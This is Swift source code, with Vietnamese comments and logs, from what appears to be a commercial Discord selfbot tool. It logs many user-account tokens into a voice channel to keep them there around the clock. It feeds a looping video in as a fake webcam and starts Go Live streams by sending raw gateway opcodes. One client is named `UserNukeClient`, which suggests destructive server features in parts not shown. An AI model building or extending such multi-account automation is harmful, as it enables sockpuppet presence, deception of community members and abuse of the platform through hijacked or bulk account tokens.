        voiceHeartbeatTask = Task { [weak self] in
            while !Task.isCancelled {
                try? await Task.sleep(nanoseconds: UInt64(intervalSec * 1_000_000_000))
                guard let self = self, self.voiceWs != nil else { break }
                let nowMs = Int(Date().timeIntervalSince1970 * 1000)
                await self.sendVoiceJSON([
                    "op": 3,
                    "d": [
                        "t": nowMs,
                        "seq_ack": self.voiceSeq
                    ]
                ])
            }
        }
    }

    private func sendVoiceIdentify(guildId: String, sessionId: String, token: String) async {
        var uid = self.userId
        if (uid.isEmpty || uid == "0"), let ext = extractUserId(from: self.token) {
            uid = ext
            self.userId = ext
        }

        var d: [String: Any] = [
            "server_id": guildId,
            "user_id": uid,
            "session_id": sessionId,
            "token": token,
            "max_dave_protocol_version": DaveE2EESession.maxProtocolVersion
        ]
        if enableVideoCapabilities, let rid = RemoteFeatureVault.shared.voiceConfig(scope: scope)?.stream_rid, !rid.isEmpty {
            d["video"] = true
            d["streams"] = [
                ["type": "screen", "rid": rid, "quality": 100]
            ]
        }
        let payload: [String: Any] = [
            "op": 0,
            "d": d
        ]
        log("Gửi Voice Identify v8: Server=\(guildId), User=\(uid), Session=\(sessionId.prefix(8))..., DAVE=\(DaveE2EESession.maxProtocolVersion)...")
        await sendVoiceJSON(payload)
    }

    // MARK: - FAKE CAM (CAMERA ẢO TRÊN KÊNH VOICE CHÍNH)
    func setFakeCam(enabled: Bool, profile: DiscordStreamProfile?) {
        if enabled, let prof = profile {
            self.desiredFakeCamProfile = prof
            self.selfVideo = true
            self.hasLoggedCamVideoStart = false
            self.hasLoggedCamDaveErr = false
            sendVoiceStateUpdate()
            if isVoiceUDPReady {
                Task { [weak self] in
                    await self?.applyFakeCamOnVoice(enabled: true, profile: prof)
                }
            }
        } else {
            self.desiredFakeCamProfile = nil
            self.selfVideo = false
            self.hasLoggedCamVideoStart = false
            sendVoiceStateUpdate()
            Task { [weak self] in
                await self?.applyFakeCamOnVoice(enabled: false, profile: nil)
            }
        }
    }

    private func applyFakeCamOnVoice(enabled: Bool, profile: DiscordStreamProfile?) async {
        if enabled, let prof = profile, videoSsrc != 0, let rid = RemoteFeatureVault.shared.voiceConfig(scope: scope)?.stream_rid, !rid.isEmpty {
            let d: [String: Any] = [
                "audio_ssrc": ssrc,
                "video_ssrc": videoSsrc,
                "rtx_ssrc": rtxSsrc,
                "streams": [[
                    "type": "video",
                    "rid": rid,
                    "ssrc": videoSsrc,
                    "active": true,
                    "quality": 100,
                    "rtx_ssrc": rtxSsrc,
                    "max_bitrate": prof.maxBitrateKbps * 1000,
                    "max_framerate": prof.fps,
                    "max_resolution": [
                        "type": "fixed",
                        "width": prof.width,
                        "height": prof.height
                    ]
                ]]
            ]
            await sendVoiceJSON(["op": 12, "d": d])
            DispatchQueue.main.async { self.isFakeCamActive = true }
            self.onRequestCamKeyFrame?()
            log("🎥 Đã bật Fake Cam (\(prof.width)x\(prof.height)@\(prof.fps)fps)")
        } else {
            let d: [String: Any] = [
                "audio_ssrc": ssrc,
                "video_ssrc": 0,
                "rtx_ssrc": 0,
                "streams": []
            ]
            await sendVoiceJSON(["op": 12, "d": d])
            DispatchQueue.main.async { self.isFakeCamActive = false }
        }
    }

    /// Gửi khung hình H.264 Annex-B cho Fake Cam qua WebRTC DTLS-SRTP (hoặc UDP fallback)
    func sendCamVideoFrame(_ annexBFrame: Data, frametimeMs: Double) {
        guard isVoiceUDPReady, isFakeCamActive, videoSsrc != 0 else { return }

        if let rtc = self.webrtcClient {
            guard rtc.isConnected else { return }
            if rtc.takeKeyframeRequest() {
                onRequestCamKeyFrame?()
            }

            let frameToSend: Data
            if let dave = self.daveSession, dave.isEncryptionRequired {
                if let encrypted = dave.encryptVideoH264(annexBFrame) {
                    frameToSend = encrypted
                } else {
                    if dave.canEncrypt && !hasLoggedCamDaveErr {
                        hasLoggedCamDaveErr = true
                        log("⚠️ Lỗi DAVE mã hóa khung Fake Cam H.264 (\(annexBFrame.count)B)")
                    }
                    return
                }
            } else {
                frameToSend = annexBFrame
            }

            let sent = rtc.sendH264(frameToSend, frametimeMs: frametimeMs)
            if !hasLoggedCamVideoStart && sent {
                hasLoggedCamVideoStart = true
                log("🎥 Fake Cam WebRTC đang phát hình H.264 (\(frameToSend.count)B)!")
            }
            return
        }

        guard let key = secretKey, key.count == 32 else { return }

        let frameToSend: Data
        if let dave = self.daveSession, dave.isEncryptionRequired {
            if let encrypted = dave.encryptVideoH264(annexBFrame) {
                frameToSend = encrypted
            } else {
                if dave.canEncrypt && !hasLoggedCamDaveErr {
                    hasLoggedCamDaveErr = true
                    log("⚠️ Lỗi DAVE mã hóa khung Fake Cam H.264 (\(annexBFrame.count)B)")
                }
                return
            }
        } else {
            frameToSend = annexBFrame
        }

        let pkts = camVideoPacketizer.sendFrame(
            annexBFrame: frameToSend,
            frametimeMs: frametimeMs,
            secretKey: key,
            encryptionMode: encryptionMode,
            nonceBox: transportNonce,
            udpClient: udpClient
        )

        if !hasLoggedCamVideoStart && pkts > 0 {
            hasLoggedCamVideoStart = true
            log("🎥 Đang phát hình Fake Cam H.264 (\(frameToSend.count)B → \(pkts) gói RTP)!")
        }
    }

    // MARK: - GO LIVE STREAM (OP 18 STREAM_CREATE / OP 22 PAUSE / OP 19 DELETE)
    private func makeStreamKey() -> String {
        let gid = currentGuildId ?? ""
        let cid = currentChannelId ?? ""
        var uid = self.userId
        if (uid.isEmpty || uid == "0"), let ext = extractUserId(from: self.token) {
            uid = ext
            self.userId = ext
        }
        return "guild:\(gid):\(cid):\(uid)"
    }

    private func sendMainGatewayJSON(_ payload: [String: Any]) {
        guard let ws = wsTask else { return }
        if let data = try? JSONSerialization.data(withJSONObject: payload),
           let str = String(data: data, encoding: .utf8) {
            Task { try? await ws.send(.string(str)) }
        }
    }

    func startGoLive(profile: DiscordStreamProfile) {
        desiredGoLiveProfile = profile
        guard let gid = currentGuildId, let cid = currentChannelId,
              let sid = voiceSessionId, !sid.isEmpty else {
            return
        }

        streamSession?.stop()
        streamSession = nil
        pendingStreamServerId = nil
        pendingStreamEndpoint = nil
        pendingStreamToken = nil

        let streamKey = makeStreamKey()
        pendingStreamKey = streamKey
        log("📺 Đang khởi tạo Go Live Stream (\(profile.label))...")

        // Op 18: STREAM_CREATE
        sendMainGatewayJSON([
            "op": 18,
            "d": [
                "type": "guild",
                "guild_id": gid,
                "channel_id": cid,
                "preferred_region": NSNull()
            ]
        ])
        // Op 22: STREAM_SET_PAUSED (paused: false)
        sendMainGatewayJSON([
            "op": 22,
            "d": [
                "stream_key": streamKey,
                "paused": false
            ]
        ])
    }

    func stopGoLive() {
        let hadStream = (streamSession != nil || desiredGoLiveProfile != nil || isGoLiveActive)
        desiredGoLiveProfile = nil
        streamSession?.stop()
        streamSession = nil
        pendingStreamServerId = nil
        pendingStreamEndpoint = nil
        pendingStreamToken = nil

        if hadStream {
            let streamKey = pendingStreamKey ?? makeStreamKey()
            sendMainGatewayJSON([
                "op": 19,
                "d": ["stream_key": streamKey]
            ])
            log("⏹ Đã tắt Go Live Stream.")
        }
        pendingStreamKey = nil
        DispatchQueue.main.async { self.isGoLiveActive = false }
    }

    private func tryConnectStreamMediaSession() {
        guard let prof = desiredGoLiveProfile,
              let rtcServerId = pendingStreamServerId, !rtcServerId.isEmpty,
              let streamKey = pendingStreamKey, !streamKey.isEmpty,
              let endpoint = pendingStreamEndpoint, !endpoint.isEmpty,
              let sToken = pendingStreamToken, !sToken.isEmpty,
              let vSid = voiceSessionId, !vSid.isEmpty else { return }

        if let cur = streamSession, cur.token == sToken, cur.rtcServerId == rtcServerId {
            return
        }

        streamSession?.stop()
        let ss = DiscordStreamMediaSession(
            rtcServerId: rtcServerId,
            streamKey: streamKey,
            userId: self.userId,
            sessionId: vSid,
            token: sToken,
            endpoint: endpoint,
            username: self.username
        )
        ss.targetWidth = prof.width
        ss.targetHeight = prof.height
        ss.targetFps = prof.fps
        ss.targetMaxBitrateKbps = prof.maxBitrateKbps
        ss.onLog = { [weak self] msg in
            DispatchQueue.main.async {
                self?.onLog?(msg)
            }
        }
        ss.onReady = { [weak self] in
            DispatchQueue.main.async {
                self?.isGoLiveActive = true
            }
            self?.onGoLiveReady?()
        }
        ss.onRequestKeyFrame = { [weak self] in
            self?.onRequestGoLiveKeyFrame?()
        }
        self.streamSession = ss
        ss.connect()
    }

    func sendGoLiveVideoFrame(_ annexBFrame: Data, frametimeMs: Double) {
        streamSession?.sendVideoH264Frame(annexBFrame, frametimeMs: frametimeMs)
    }

    func sendGoLiveAudioPacket(_ opusPayload: Data) {
        streamSession?.sendOpusPacket(opusPayload)
    }

    func setSpeaking(_ speaking: Bool) {
        self.isSpeaking = speaking
        sendSpeaking(speaking)
    }

    /// Gửi lại Op 5 Speaking + 5 khung im lặng Opus để SFU Discord mở luồng âm thanh ngay lập tức (kể cả khi Token vào muộn / chuyển DAVE epoch!)
    func primeSpeakingChannel() {
        sendSpeaking(true)
        let silence = Data([0xF8, 0xFF, 0xFE])
        for _ in 0..<5 {
            sendOpusPacket(silence)
        }
    }

    private func sendSpeaking(_ speaking: Bool) {
        guard let ws = voiceWs, ssrc != 0 else { return }
        let payload: [String: Any] = [
            "op": 5,
            "d": [
                "speaking": speaking ? 1 : 0,
                "delay": 0,
                "ssrc": ssrc
            ]
        ]
        if let data = try? JSONSerialization.data(withJSONObject: payload),
           let str = String(data: data, encoding: .utf8) {
            ws.sendText(str)
        }
    }

    /// Truyền gói tin âm thanh Opus trực tiếp vào kênh thoại qua WebRTC DTLS-SRTP hoặc UDP RTP (DAVE E2EE)
    func sendOpusPacket(_ opusPayload: Data) {
        guard isVoiceUDPReady else { return }

        let silenceFrame = Data([0xF8, 0xFF, 0xFE])
        let mediaPayload: Data
        if let dave = self.daveSession, dave.isEncryptionRequired {
            if let encrypted = dave.encryptOpus(opusPayload) {
                mediaPayload = encrypted
                if !self.hasLoggedAudioStart && opusPayload != silenceFrame {
                    self.hasLoggedAudioStart = true
                    log("🔊 Đang truyền âm thanh Opus + DAVE E2EE vào kênh thoại!")
                }
            } else {
                // DAVE đang chờ hoàn tất MLS transition -> gửi khung im lặng để giữ luồng
                mediaPayload = silenceFrame
            }
        } else {
            mediaPayload = opusPayload
            if !self.hasLoggedAudioStart && opusPayload != silenceFrame {
                self.hasLoggedAudioStart = true
                log("🔊 Đang truyền âm thanh Opus vào kênh thoại!")
            }
        }

        if let rtc = self.webrtcClient, rtc.isConnected {
            rtc.sendOpus(mediaPayload)
            return
        }

        guard let key = secretKey, key.count == 32 else { return }

        packetLock.lock()
        let seq = rtpSequence
        let ts = rtpTimestamp
        rtpSequence = rtpSequence &+ 1
        rtpTimestamp = rtpTimestamp &+ 960
        packetLock.unlock()

        let nonceVal = transportNonce.next()

        // 12-byte RTP Header
        var header = [UInt8](repeating: 0, count: 12)
        header[0] = 0x80
        header[1] = 0x78 // Payload type 120 (Opus)
        header[2] = UInt8((seq >> 8) & 0xFF)
        header[3] = UInt8(seq & 0xFF)
        header[4] = UInt8((ts >> 24) & 0xFF)
        header[5] = UInt8((ts >> 16) & 0xFF)
        header[6] = UInt8((ts >> 8) & 0xFF)
        header[7] = UInt8(ts & 0xFF)
        header[8] = UInt8((ssrc >> 24) & 0xFF)
        header[9] = UInt8((ssrc >> 16) & 0xFF)
        header[10] = UInt8((ssrc >> 8) & 0xFF)
        header[11] = UInt8(ssrc & 0xFF)

        let noncePrefix: [UInt8] = [
            UInt8((nonceVal >> 24) & 0xFF),
            UInt8((nonceVal >> 16) & 0xFF),
            UInt8((nonceVal >> 8) & 0xFF),
            UInt8(nonceVal & 0xFF)
        ]

        if useXChaCha20Mode {
            var nonce24 = [UInt8](repeating: 0, count: 24)
            nonce24[0] = noncePrefix[0]
            nonce24[1] = noncePrefix[1]
            nonce24[2] = noncePrefix[2]
            nonce24[3] = noncePrefix[3]

            let cipherData: Data? = key.withUnsafeBytes { keyRaw in
                header.withUnsafeBufferPointer { aadBuf in
                    mediaPayload.withUnsafeBytes { ptRaw in
                        guard let kPtr = keyRaw.bindMemory(to: UInt8.self).baseAddress,
                              let pPtr = ptRaw.bindMemory(to: UInt8.self).baseAddress else { return nil }
                        let out = dave_xchacha20_poly1305_encrypt(kPtr, nonce24, aadBuf.baseAddress, header.count, pPtr, mediaPayload.count)
                        return consumeDaveBuffer(out)
                    }
                }
            }
            if let ct = cipherData {
                var packet = Data(header)
                packet.append(ct)
                packet.append(contentsOf: noncePrefix)
                udpClient.sendPacket(packet)
            }
        } else {
            // AES-256-GCM RTP transport: 4-byte counter (BE) + 8 bytes zero = 12 bytes nonce
            var nonceBytes = [UInt8](repeating: 0, count: 12)
            nonceBytes[0] = noncePrefix[0]
            nonceBytes[1] = noncePrefix[1]
            nonceBytes[2] = noncePrefix[2]
            nonceBytes[3] = noncePrefix[3]

            do {
                let nonce = try AES.GCM.Nonce(data: nonceBytes)
                let symKey = SymmetricKey(data: key)
                let sealed = try AES.GCM.seal(mediaPayload, using: symKey, nonce: nonce, authenticating: Data(header))

                // Packet = Header (12) + Ciphertext + Tag (16) + Nonce Suffix (4)
                var packet = Data(header)
                packet.append(sealed.ciphertext)
                packet.append(sealed.tag)
                packet.append(contentsOf: noncePrefix)

                udpClient.sendPacket(packet)
            } catch {
                // Transport encrypt error
            }
        }
    }

    private func handleFatalGatewayClose(code: Int) {
        packetLock.lock()
        let alreadyHandled = isFatalAuthRejected
        isFatalAuthRejected = true
        isManuallyStopped = true
        packetLock.unlock()

        gatewayReconnectTask?.cancel(); gatewayReconnectTask = nil
        voiceReconnectTask?.cancel(); voiceReconnectTask = nil
        voiceJoinDelayTask?.cancel(); voiceJoinDelayTask = nil
        listenTask?.cancel(); listenTask = nil
        heartbeatTask?.cancel(); heartbeatTask = nil
        wsTask = nil
        gatewaySessionId = nil
        gatewaySeq = nil
        DiscordTokenSessionPool.shared.evict(token: token)

        DispatchQueue.main.async {
            self.isConnected = false
            self.isJoined = false
            self.isVoiceUDPReady = false
        }
        if !alreadyHandled {
            log("❌ Gateway từ chối xác thực (Mã \(code)) — đã dừng kết nối (Token không hợp lệ hoặc đã bị Discord thu hồi).")
        }
    }

    func urlSession(_ session: URLSession, webSocketTask: URLSessionWebSocketTask, didCloseWith closeCode: URLSessionWebSocketTask.CloseCode, reason: Data?) {
        let reasonStr = reason.flatMap { String(data: $0, encoding: .utf8) } ?? ""
        let label = (webSocketTask === wsTask) ? "Gateway chính" : "Voice WebSocket"
        let code = closeCode.rawValue
        if webSocketTask === wsTask && (code == 4004 || (4010...4014).contains(code)) {
            handleFatalGatewayClose(code: code)
            return
        }
        log("\(label) đóng [Mã \(code)]: \(reasonStr)")
    }

    func stop() {
        isManuallyStopped = true
        gatewayReconnectTask?.cancel(); gatewayReconnectTask = nil
        voiceReconnectTask?.cancel(); voiceReconnectTask = nil
        voiceJoinDelayTask?.cancel(); voiceJoinDelayTask = nil
        voiceRejoinAttemptCount = 0
        stopGoLive()
        isVoiceConnecting = false
        activeVoiceToken = nil
        activeVoiceSessionId = nil
        voiceSessionId = nil
        voiceToken = nil
        voiceEndpoint = nil
        gatewaySeq = nil
        gatewaySessionId = nil
        desiredFakeCamProfile = nil
        hasLoggedAudioStart = false
        hasLoggedDaveReady = false
        hasLoggedCamVideoStart = false
        hasSentVoiceIdentify = false
        hasSentSelectProtocol = false

        heartbeatTask?.cancel(); heartbeatTask = nil
        listenTask?.cancel(); listenTask = nil

        let closingWs = wsTask
        let closingSession = gatewaySession
        wsTask = nil
        gatewaySession = nil

        if let gid = currentGuildId, !gid.isEmpty, let ws = closingWs {
            let payload: [String: Any] = [
                "op": 4,
                "d": [
                    "guild_id": gid,
                    "channel_id": NSNull(),
                    "self_mute": false,
                    "self_deaf": false,
                    "self_video": false
                ]
            ]
            if let data = try? JSONSerialization.data(withJSONObject: payload),
               let str = String(data: data, encoding: .utf8) {
                Task {
                    try? await ws.send(.string(str))
                    try? await Task.sleep(nanoseconds: 120_000_000)
                    ws.cancel(with: .normalClosure, reason: nil)
                    closingSession?.invalidateAndCancel()
                }
            } else {
                ws.cancel(with: .normalClosure, reason: nil)
                closingSession?.invalidateAndCancel()
            }
        } else {
            closingWs?.cancel(with: .normalClosure, reason: nil)
            closingSession?.invalidateAndCancel()
        }

        voiceHeartbeatTask?.cancel(); voiceHeartbeatTask = nil
        udpKeepAliveTask?.cancel(); udpKeepAliveTask = nil
        webrtcMonitorTask?.cancel(); webrtcMonitorTask = nil
        webrtcClient?.close(); webrtcClient = nil
        voiceListenTask?.cancel(); voiceListenTask = nil
        voiceWs?.close(); voiceWs = nil
        voiceEndpointRetryCount = 0
        daveSession?.destroy(); daveSession = nil
        pendingExternalSenderData = nil
        useXChaCha20Mode = false
        udpClient.close()

        DispatchQueue.main.async {
            self.isConnected = false
            self.isJoined = false
            self.isSpeaking = false
            self.isVoiceUDPReady = false
            self.isFakeCamActive = false
            self.isGoLiveActive = false
        }
        log("Đã ngắt kết nối.")
    }
}

// MARK: - LOG ENTRY
typealias VoiceRoomLog = VoiceLogEntry
struct VoiceLogEntry: Identifiable {
    var id: UUID = UUID()
    let timestamp: Date
    let message: String

    init(id: UUID = UUID(), timestamp: Date, message: String) {
        self.id = id
        self.timestamp = timestamp
        self.message = message
    }
}

// ==============================================================================
// MARK: - VOICE ROOM MANAGER (TREO ROOM 24/7 + FAKE CAM + GO LIVE STREAM)
// ==============================================================================
@MainActor
final class VoiceRoomManager: ObservableObject {
    static let shared = VoiceRoomManager()

    @Published var isRunning = false
    @Published var targetChannelId = ""
    @Published var selectedGuild: Guild? = nil
    @Published var selectedChannel: Channel? = nil
    @Published var voiceChannels: [Channel] = []
    @Published var isLoadingChannels = false

    @Published var multiTokenMode = true
    @Published var selfMute = false
    @Published var selfDeaf = false
    @Published var selfVideo = false

    // Cấu hình Fake Cam + Go Live Stream (từ room.js)
    @Published var videoQualityMode: TreoVideoQualityMode = .autoNitro
    @Published var streamMedia: TreoMediaSource? = nil
    @Published var camMedia: TreoMediaSource? = nil
    @Published var isStreamEnabled: Bool = false
    @Published var isCamEnabled: Bool = false
    @Published var streamCacheStatus: H264CacheStatus = .none
    @Published var camCacheStatus: H264CacheStatus = .none

    @Published var sessions: [VoiceGatewaySession] = [] {
        didSet {
            audioSessionsBox.set(sessions)
        }
    }
    @Published var elapsedSeconds: Int = 0
    @Published var logs: [VoiceLogEntry] = []

    nonisolated let audioSessionsBox = ThreadSafeVoiceSessionBox()
    nonisolated func sessionsSnapshotForAudio() -> [VoiceGatewaySession] {
        audioSessionsBox.get()
    }

    private var timer: Timer?
    private var joinTask: Task<Void, Never>?
    private var activeChannelName: String = ""
    private var activeResolvedGuildId: String = ""
    private let goLiveEngine = TreoMediaBroadcastEngine()
    private let fakeCamEngine = TreoMediaBroadcastEngine()
    private var streamCacheListener: (H264FullVideoCacheSession, UUID)?
    private var camCacheListener: (H264FullVideoCacheSession, UUID)?

    private init() {}

    var activeProfile: DiscordStreamProfile {
        let hasNitro = sessions.contains { $0.premiumType == 1 || $0.premiumType == 2 }
        return videoQualityMode.resolveProfile(hasNitroAccount: hasNitro)
    }

    private func camProfile(from base: DiscordStreamProfile) -> DiscordStreamProfile {
        DiscordStreamProfile(
            width: base.width,
            height: base.height,
            fps: base.fps,
            bitrateKbps: max(400, Int(Double(base.bitrateKbps) * 0.7)),
            maxBitrateKbps: base.maxBitrateKbps,
            label: base.label
        )
    }

    /// Tự động chuẩn bị Full-Video H.264 0%-GPU cache ngay khi chọn file video để thoát app phát trọn video!
    func prepareBackgroundCache(forStream: Bool) {
        if forStream {
            if let old = streamCacheListener { old.0.removeListener(old.1); streamCacheListener = nil }
            streamCacheStatus = .none
        } else {
            if let old = camCacheListener { old.0.removeListener(old.1); camCacheListener = nil }
            camCacheStatus = .none
        }

        let media = forStream ? streamMedia : camMedia
        guard let src = media, !src.isVirtualPattern, !src.isAudioOnly, let url = src.url else {
            return
        }
        if src.isStaticImage {
            if forStream { self.streamCacheStatus = .directPassthrough }
            else { self.camCacheStatus = .directPassthrough }
            return
        }

        let prof = forStream ? activeProfile : camProfile(from: activeProfile)
        let targetId = src.id

        Task.detached(priority: .userInitiated) { [weak self] in
            let asset = AVURLAsset(url: url)
            guard let track = asset.tracks(withMediaType: .video).first else { return }
            let isDirect = TreoMediaBroadcastEngine.canUseDirectH264Passthrough(asset: asset, track: track, profile: prof)

            await MainActor.run { [weak self] in
                guard let self = self else { return }
                let curMedia = forStream ? self.streamMedia : self.camMedia
                guard curMedia?.id == targetId else { return }

                if isDirect {
                    if forStream { self.streamCacheStatus = .directPassthrough }
                    else { self.camCacheStatus = .directPassthrough }
                    return
                }

                let sess = H264FullVideoCacheManager.shared.getOrCreateSession(
                    url: url,
                    title: src.title,
                    profile: prof
                )
                let lid = sess.addListener(
                    onStatus: { [weak self] st in
                        Task { @MainActor [weak self] in
                            guard let self = self else { return }
                            if forStream {
                                if self.streamMedia?.id == targetId { self.streamCacheStatus = st }
                            } else {
                                if self.camMedia?.id == targetId { self.camCacheStatus = st }
                            }
                        }
                    },
                    onLog: { [weak self] msg in
                        Task { @MainActor [weak self] in
                            self?.addLog(msg)
                        }
                    }
                )
                if forStream {
                    self.streamCacheListener = (sess, lid)
                } else {
                    self.camCacheListener = (sess, lid)
                }
                sess.startOrResumePreparation()
            }
        }
    }

    func loadVoiceChannels(guild: Guild, token: String) async {
        selectedGuild = guild
        selectedChannel = nil
        isLoadingChannels = true
        voiceChannels = []
        guard await LicenseManager.shared.authorizeFeature(.voice) else {
            addLog("❌ Xác thực key chức năng Voice thất bại")
            isLoadingChannels = false
            return
        }
        do {
            let all: [Channel] = try await UserNukeClient(token: token, scope: .voice).getChannels(guild.id)
            let vcs = all.filter { $0.type == 2 || $0.type == 13 }.sorted { ($0.position ?? 0) < ($1.position ?? 0) }
            self.voiceChannels = vcs
            if let first = vcs.first {
                self.selectedChannel = first
                self.targetChannelId = first.id
            }
        } catch {
            addLog("Lỗi lấy danh sách Voice: \(error.localizedDescription)")
        }
        isLoadingChannels = false
    }

    // MARK: - MEDIA PICKER CHO GO LIVE STREAM & FAKE CAM (HỖ TRỢ MP4/MOV/MP3/M4A/WAV)
    func pickMediaFile(url: URL, forStream: Bool) {
        let accessed = url.startAccessingSecurityScopedResource()
        defer {
            if accessed { url.stopAccessingSecurityScopedResource() }
        }

        let fm = FileManager.default
        let cacheDir = fm.urls(for: .cachesDirectory, in: .userDomainMask).first?.appendingPathComponent("TreoMedia", isDirectory: true)
        if let dir = cacheDir {
            try? fm.createDirectory(at: dir, withIntermediateDirectories: true)
        }

        var finalURL = url
        if let dir = cacheDir {
            let safeName = "\(UUID().uuidString.prefix(8))_\(url.lastPathComponent)"
            let dest = dir.appendingPathComponent(safeName)
            if (try? fm.copyItem(at: url, to: dest)) != nil {
                finalURL = dest
            }
        }

        let ext = finalURL.pathExtension.lowercased()
        let imageExts: Set<String> = ["jpg", "jpeg", "png", "heic", "heif", "webp", "gif", "bmp"]
        let audioExts: Set<String> = ["mp3", "m4a", "wav", "flac", "aac", "ogg", "caf"]
        let isStaticImage = imageExts.contains(ext)
        let hasVideoTrack: Bool
        if isStaticImage || audioExts.contains(ext) {
            hasVideoTrack = false
        } else {
            let asset = AVURLAsset(url: finalURL)
            hasVideoTrack = !asset.tracks(withMediaType: .video).isEmpty
        }
        let isAudioOnly = !isStaticImage && (audioExts.contains(ext) || !hasVideoTrack)

        let source = TreoMediaSource(
            id: UUID(),
            title: url.lastPathComponent,
            url: finalURL,
            isAudioOnly: isAudioOnly,
            isVirtualPattern: false,
            isStaticImage: isStaticImage
        )

        let mediaKindLabel = isStaticImage ? " (Ảnh HD → 0% GPU)" : (isAudioOnly ? " (Audio → Màn đen)" : "")
        if forStream {
            self.streamMedia = source
            self.isStreamEnabled = true
            addLog("📺 Đã nạp Stream: \(source.title)\(mediaKindLabel)")
            prepareBackgroundCache(forStream: true)
            if isRunning { reconcileStream() }
        } else {
            self.camMedia = source
            self.isCamEnabled = true
            self.selfVideo = true
            addLog("🎥 Đã nạp Fake Cam: \(source.title)\(mediaKindLabel)")
            prepareBackgroundCache(forStream: false)
            if isRunning { reconcileCam() }
        }
    }

    func selectVirtualMedia(_ source: TreoMediaSource, forStream: Bool) {
        if forStream {
            self.streamMedia = source
            self.isStreamEnabled = true
            prepareBackgroundCache(forStream: true)
            addLog("📺 Đã chọn Stream mẫu: \(source.title)")
            if isRunning { reconcileStream() }
        } else {
            self.camMedia = source
            self.isCamEnabled = true
            self.selfVideo = true
            prepareBackgroundCache(forStream: false)
            addLog("🎥 Đã chọn Fake Cam mẫu: \(source.title)")
            if isRunning { reconcileCam() }
        }
    }

    func setStreamEnabled(_ enabled: Bool) {
        if enabled && streamMedia == nil {
            streamMedia = .virtualCamPattern
        }
        isStreamEnabled = enabled
        if isRunning {
            reconcileStream()
        }
    }

    func clearStreamMedia() {
        isStreamEnabled = false
        streamMedia = nil
        prepareBackgroundCache(forStream: true)
        if isRunning {
            reconcileStream()
        }
    }

    func setCamEnabled(_ enabled: Bool) {
        if enabled && camMedia == nil {
            camMedia = .virtualCamPattern
        }
        isCamEnabled = enabled
        selfVideo = enabled
        if isRunning {
            reconcileCam()
        }
    }

    func clearCamMedia() {
        isCamEnabled = false
        selfVideo = false
        camMedia = nil
        prepareBackgroundCache(forStream: false)
        if isRunning {
            reconcileCam()
        }
    }

    func updateQualityMode(_ mode: TreoVideoQualityMode) {
        self.videoQualityMode = mode
        prepareBackgroundCache(forStream: true)
        prepareBackgroundCache(forStream: false)
        if isRunning {
            if isStreamEnabled { reconcileStream() }
            if isCamEnabled { reconcileCam() }
        }
    }

    func reconcileStream() {
        goLiveEngine.stop()
        guard isRunning, isStreamEnabled, let media = streamMedia else {
            for s in sessions {
                s.stopGoLive()
            }
            syncVoiceNowPlaying()
            return
        }

        let prof = activeProfile
        prepareBackgroundCache(forStream: true)
        syncVoiceNowPlaying()
        addLog("▶ GO LIVE (\(prof.label) • Loop ∞): \(media.title)")
        for s in sessions {
            s.startGoLive(profile: prof)
        }

        let activeList = sessions
        goLiveEngine.start(
            source: media,
            profile: prof,
            includeAudio: true,
            onVideoFrame: { annexB, frametimeMs in
                for s in activeList where s.isGoLiveActive {
                    s.sendGoLiveVideoFrame(annexB, frametimeMs: frametimeMs)
                }
            },
            onAudioFrame: { opus in
                for s in activeList where s.isGoLiveActive {
                    s.sendGoLiveAudioPacket(opus)
                }
            },
            onLog: { [weak self] msg in
                DispatchQueue.main.async { self?.addLog(msg) }
            }
        )
    }

    func reconcileCam() {
        fakeCamEngine.stop()
        guard isRunning, isCamEnabled, let media = camMedia else {
            self.selfVideo = false
            for s in sessions {
                s.setFakeCam(enabled: false, profile: nil)
            }
            syncVoiceNowPlaying()
            return
        }

        self.selfVideo = true
        let baseProf = activeProfile
        let camProf = camProfile(from: baseProf)
        prepareBackgroundCache(forStream: false)
        syncVoiceNowPlaying()

        addLog("▶ FAKE CAM (\(camProf.label) • Loop ∞): \(media.title)")
        for s in sessions {
            s.setFakeCam(enabled: true, profile: camProf)
        }

        let activeList = sessions
        fakeCamEngine.start(
            source: media,
            profile: camProf,
            includeAudio: false,
            onVideoFrame: { annexB, frametimeMs in
                for s in activeList where s.isFakeCamActive {
                    s.sendCamVideoFrame(annexB, frametimeMs: frametimeMs)
                }
            },
            onAudioFrame: nil,
            onLog: { [weak self] msg in
                DispatchQueue.main.async { self?.addLog(msg) }
            }
        )
    }

    func startTreo(guildId: String, channelId: String, channelName: String, tokens: [TokenInfo]) {
        guard !tokens.isEmpty else {
            addLog("Không có token nào được chọn")
            return
        }

        guard MultiTaskCoordinator.shared.preflightStart(group: .voice, displayLabel: "Treo Room 24/7") else {
            addLog("⛔ Không thể bắt đầu Treo Room do xung đột hoặc Key chưa mở Chạy Song Song")
            return
        }

        stopTreo()

        isRunning = true
        elapsedSeconds = 0
        activeChannelName = channelName
        activeResolvedGuildId = guildId
        logs = []

        addLog("Bắt đầu treo room [\(channelName)] (\(tokens.count) tài khoản)")

        MultiTaskCoordinator.shared.registerActive(
            .voice,
            label: "Treo Room 24/7",
            requiredScopes: [.voice],
            stopHandler: { [weak self] in self?.stopTreo() }
        )
        BackgroundManager.shared.start(tag: "treo")
        NowPlayingHelper.shared.registerSession(
            NowPlayingSessionState(
                feature: .treoVoice,
                title: "Treo Voice • \(channelName)",
                detail: "0/\(tokens.count) token • Đang vào phòng...",
                controlsHint: "⏸ Tắt/Mở Mic • ◀◀ Cam • ▶▶ Go Live",
                isPaused: selfMute,
                elapsedTime: 0,
                duration: 0,
                isLiveStream: true,
                onPlay: { [weak self] in
                    guard let self = self else { return }
                    self.updateToggles(mute: false, deaf: self.selfDeaf, video: self.selfVideo)
                },
                onPause: { [weak self] in
                    guard let self = self else { return }
                    self.updateToggles(mute: true, deaf: self.selfDeaf, video: self.selfVideo)
                },
                onStop: { [weak self] in self?.stopTreo() },
                onNext: { [weak self] in
                    guard let self = self else { return }
                    self.setStreamEnabled(!self.isStreamEnabled)
                },
                onPrevious: { [weak self] in
                    guard let self = self else { return }
                    self.setCamEnabled(!self.isCamEnabled)
                }
            ),
            focus: true
        )

        var newSessions = [VoiceGatewaySession]()
        for t in tokens {
            let session = VoiceGatewaySession(tokenInfo: t)
            session.onLog = { [weak self] msg in
                self?.addLog(msg)
            }
            session.onResolvedGuildId = { [weak self] gid in
                Task { @MainActor [weak self] in
                    guard let self = self, self.activeResolvedGuildId.isEmpty, !gid.isEmpty else { return }
                    self.activeResolvedGuildId = gid
                }
            }
            session.onVoiceUDPReady = { [weak self, weak session] in
                Task { @MainActor [weak self, weak session] in
                    guard let self = self, self.isRunning else { return }
                    if self.isCamEnabled {
                        self.fakeCamEngine.requestKeyFrame()
                    }
